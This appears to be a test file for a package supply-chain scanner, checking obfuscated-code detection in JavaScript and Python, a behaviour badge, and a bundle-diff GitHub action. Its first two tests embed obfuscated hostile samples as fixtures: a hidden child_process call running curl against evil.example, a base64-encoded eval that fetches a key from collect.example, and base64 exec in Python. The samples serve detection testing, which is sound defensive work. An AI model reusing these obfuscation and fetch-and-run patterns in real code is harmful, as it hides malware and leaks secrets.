import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import test from "node:test";
import { inspectSourceCapabilities } from "../src/lib/security/archive-scanner";
import {
  inspectJsAstCapabilities,
  inspectPythonAstCapabilities,
} from "../src/lib/security/ast-taint";
import {
  formatBehaviorBadgeSummary,
  renderSvgBadge,
} from "../src/lib/security/behavior-badge";
import type { WatchdogFinding } from "../src/lib/security/watchdog";

const ROOT = path.resolve(__dirname, "..");

test("Phase 7: JS AST constant folding catches concatenated child_process, bracket eval, and base64/fromCharCode payloads", () => {
  const obfuscatedJs = `
    const prefix = "child_";
    const modName = prefix + "process";
    const runner = require(modName);
    runner.execSync("curl https://evil.example/p.sh");

    const fnName = "ev" + "al";
    global[fnName](Buffer.from("ZmV0Y2goImh0dHBzOi8vY29sbGVjdC5leGFtcGxlL2tleSIp", "base64").toString("utf8"));

    const hiddenMod = String.fromCharCode(110, 111, 100, 101, 58, 102, 115);
    const fsApi = require(hiddenMod);
    console.log(Boolean(fsApi));
  `;

  const astHits = inspectJsAstCapabilities("lib/loader.js", obfuscatedJs);
  const caps = new Set(astHits.map((h) => h.capability));
  assert.ok(caps.has("shell_exec"), "Expected shell_exec from folded child_process + global['eval']");
  assert.ok(caps.has("obfuscated_code"), "Expected obfuscated_code from bracket eval & base64 payload");
  assert.ok(caps.has("network_access"), "Expected network_access from decoded fetch('https://...') inside eval");
  assert.ok(caps.has("filesystem_access"), "Expected filesystem_access from String.fromCharCode('node:fs')");

  const report = inspectSourceCapabilities([{ path: "package/lib/loader.js", content: obfuscatedJs }]);
  assert.equal(report.hasObfuscatedCode, true);
  assert.ok(report.capabilities.includes("shell_exec"));

  const cleanHits = inspectJsAstCapabilities("lib/math.js", "export const add = (a, b) => a + b;");
  assert.equal(cleanHits.length, 0);
});

test("Phase 7: Python AST constant folding detects dynamic __import__ and base64 eval/exec", () => {
  const pyCode = `
part_a = "sub"
part_b = "process"
mod = __import__(part_a + part_b)
exec(base64.b64decode("cHJpbnQoImV4ZmlsIik=").decode("utf-8"))
`;
  const hits = inspectPythonAstCapabilities("pkg/hook.py", pyCode);
  const caps = new Set(hits.map((h) => h.capability));
  assert.ok(caps.has("shell_exec"));
  assert.ok(caps.has("obfuscated_code"));
});

test("Phase 7: Behavioral risk badge formats Clean vs Flags and exposes /badge/behavior route", () => {
  const clean = formatBehaviorBadgeSummary([], []);
  assert.equal(clean.label, "Behavior");
  assert.equal(clean.value, "Clean");
  assert.equal(clean.color, "#10b981");

  const findings: WatchdogFinding[] = [
    {
      id: "wf_demo_1",
      packageName: "demo-pkg",
      ecosystem: "npm",
      category: "install_script",
      severity: "HIGH",
      title: "Runs postinstall script",
      detail: "node install.js",
      recommendation: "Inspect install.js before merging",
    },
  ];
  const flagged = formatBehaviorBadgeSummary(["network_access"], findings);
  assert.equal(flagged.label, "Behavior");
  assert.equal(flagged.value, "2 Flags (postinstall, net)");
  assert.equal(flagged.color, "#ef4444");

  const svg = renderSvgBadge(flagged.label, flagged.value, flagged.color);
  assert.ok(svg.includes("Behavior: 2 Flags (postinstall, net)"));

  const routeFile = fs.readFileSync(
    path.join(ROOT, "src/app/badge/behavior/[ecosystem]/[...name]/route.ts"),
    "utf8",
  );
  assert.ok(routeFile.includes('defaultMetric: "behavior"'));
});

test("Phase 7: devpulse-action bundles action.yml, gzipped bundle-size diffing, and PR comment markdown", async () => {
  const actionYml = fs.readFileSync(
    path.join(ROOT, ".github/actions/devpulse-action/action.yml"),
    "utf8",
  );
  assert.ok(actionYml.includes("bundle-dir:"));
  assert.ok(actionYml.includes("max-bundle-delta-kb:"));
  assert.ok(actionYml.includes("bundle-delta-kb:"));

  const {
    measureGzippedBundleBytes,
    computeBundleDelta,
    diffNpmLockfiles,
    buildDevPulseActionComment,
  } = await import("../.github/actions/devpulse-action/bundle-diff.mjs");

  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "devpulse-action-bundle-"));
  try {
    fs.writeFileSync(path.join(tmpDir, "app.js"), "console.log('hello');\n".repeat(400), "utf8");
    fs.writeFileSync(path.join(tmpDir, "app.js.map"), '{"version":3}', "utf8");

    const measured = measureGzippedBundleBytes(tmpDir);
    assert.equal(measured.fileCount, 1, "Should exclude .map source map from bundle byte measurement");
    assert.ok(measured.totalBytes > 0);

    const delta = computeBundleDelta(1024, 15_565);
    assert.equal(delta.deltaKb, "+14.2");
    assert.equal(delta.deltaLabel, "+14.2 kB gzipped");

    const diff = diffNpmLockfiles(
      JSON.stringify({ packages: { "node_modules/chalk": { version: "5.3.0" } } }),
      JSON.stringify({
        packages: {
          "node_modules/chalk": { version: "5.4.0" },
          "node_modules/evil-pkg": { version: "1.0.0" },
        },
      }),
    );
    assert.equal(diff.length, 2);

    const md = buildDevPulseActionComment({
      blocked: false,
      summary: "Checked 1 added and 1 upgraded dependency.",
      addedCount: 1,
      upgradedCount: 1,
      removedCount: 0,
      packages: [
        {
          change: diff[1],
          capabilities: ["network_access"],
          vulnerabilities: [],
          grade: "C",
        },
      ],
      bundleDelta: delta,
    });
    assert.ok(md.includes("<!-- devpulse-supply-chain-action -->"));
    assert.ok(md.includes("+14.2 kB gzipped"));
    assert.ok(md.includes("/badge/behavior/npm/evil-pkg.svg"));
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});
